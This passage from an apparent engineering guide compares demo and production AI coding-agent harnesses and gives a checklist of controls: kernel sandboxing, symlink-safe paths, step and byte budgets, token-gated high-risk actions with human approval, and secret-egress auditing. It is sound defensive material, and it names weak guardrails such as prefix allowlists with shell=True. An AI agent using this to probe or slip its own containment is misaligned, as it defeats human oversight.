2. **Automatic Function Calling (AFC):** With Python callables, the SDK runs the `while` loop internally—invoking functions on `function_call` parts and feeding `function_response` back to Gemini. (Note: `max_steps` in `run_agent`'s signature is not wired to `AutomaticFunctionCallingConfig(maximum_remote_calls=...)` yet.)
3. **Offline Parity:** When `GOOGLE_API_KEY` is unset, `run_agent` calls `list_files(".")` and returns `"mode": "offline-demo"` for deterministic CI runs in `test_agent.py`.

### 6.4 Side-by-Side Comparison: MVPs vs. Production Harnesses

| Feature | `mini-agent-go/` | `mini-agent-cli/` | Production Harness (`agy`, Claude Code, Codex CLI) |
| --- | --- | --- | --- |
| **Language & Deps** | Go 1.24, stdlib only (zero third-party deps) | Python 3.12+, `google-genai` SDK | Go / Rust / TypeScript + native OS bindings |
| **System Context** | `AGENTS.md` (truncated to 1,500 bytes) | `AGENTS.md` (truncated to 2,000 chars) | `AGENTS.md` + `CLAUDE.md` + lazy `SKILL.md` + `.mcp.json` |
| **Tool Schema Wiring** | Manual JSON payload (currently single-turn pre-fetch) | Automatic schema synthesis from Python type hints | Explicit versioned JSON Schemas + MCP `tools/list` discovery |
| **Execution Loop** | Single `ListFiles` + 1 `generateContent` HTTP call | SDK Automatic Function Calling (AFC) loop | Explicit `while` loop with `max_steps`, compaction, and HITL pauses |
| **Path Guardrail** | `filepath.Clean` + separator-safe prefix check | `Path.resolve()` (resolves symlinks) + parent check | Kernel `openat2`/`O_NOFOLLOW` or OS sandbox |
| **Shell Guardrail** | Prefix allowlist + `exec.Command` (`shell=False`) | Prefix allowlist + `subprocess.run(..., shell=True)` | Argument parsing + **Landlock / Seatbelt / Container** |
| **Output Budgeting** | `ReadFile` capped at 4,000 bytes | `read_file` 4,000 chars; shell 3,000 chars; 100 files | Head+tail truncation + spill-to-file + context compaction |
| **Observability** | `[]TraceEvent` JSON (`step`, `action`, `observation`) | `trace` list in JSON output | OpenTelemetry spans (`traceparent`), token & cost metrics |

---

## Chapter 7: Production Harness Checklist

Before trusting an internal coding agent or autonomous SRE harness in CI or on developer laptops, verify these seven engineering controls in code—not in prompts:

1. **Kernel-Enforced Sandboxing:** Wrap shell/command tools in Linux `Landlock` + `seccomp-bpf` (plus `CLONE_NEWNET` if on kernels < 6.7) or macOS `Seatbelt`, or execute inside ephemeral containers. Never rely on `shell=True` + regex/prefix filters.
2. **Symlink-Safe File Access:** Resolve symlinks (`Path.resolve()`, `filepath.EvalSymlinks`, or Go 1.24 `os.OpenRoot`) before reading or patching workspace files, and keep `.git/hooks` and `.env` outside writable/readable tool paths where appropriate.
3. **Bounded Loops & Budgets:** Enforce `max_steps`, per-command wall-clock timeouts (`killpg` on process groups), HTTP client timeouts, and hard byte caps on every tool observation.
4. **Code-Level Mutation Guardrails:** Gate high-risk actions (`create_incident`, deployments, DB migrations) behind cryptographic policy tokens (like `svc-mcp-go`'s HMAC `policy_approval_token`), mandatory `idempotency_key` deduplication, and Human-in-the-Loop (HITL) pauses.
5. **Progressive Context Disclosure:** Keep `AGENTS.md` / `CLAUDE.md` concise (< 2–4 KB), index `SKILL.md` by YAML frontmatter only until triggered, wire external systems via `.mcp.json`, and delegate large corpora to Hybrid RAG (`svc-rag-python`).
6. **Cross-Bucket Egress Awareness:** Audit how data flows from Bucket 1 (`read_file`) to Bucket 4 (`search_web` / URL fetch); block or redact secrets before outbound arguments leave your host.
7. **Deterministic Offline Mode & Tracing:** Preserve an offline mock/deterministic execution path (like `mini-agent-go` and `mini-agent-cli`) for `go test -race ./...` and `pytest` in CI, and emit structured step traces (`TraceEvent` / OpenTelemetry) for every model turn and tool invocation.
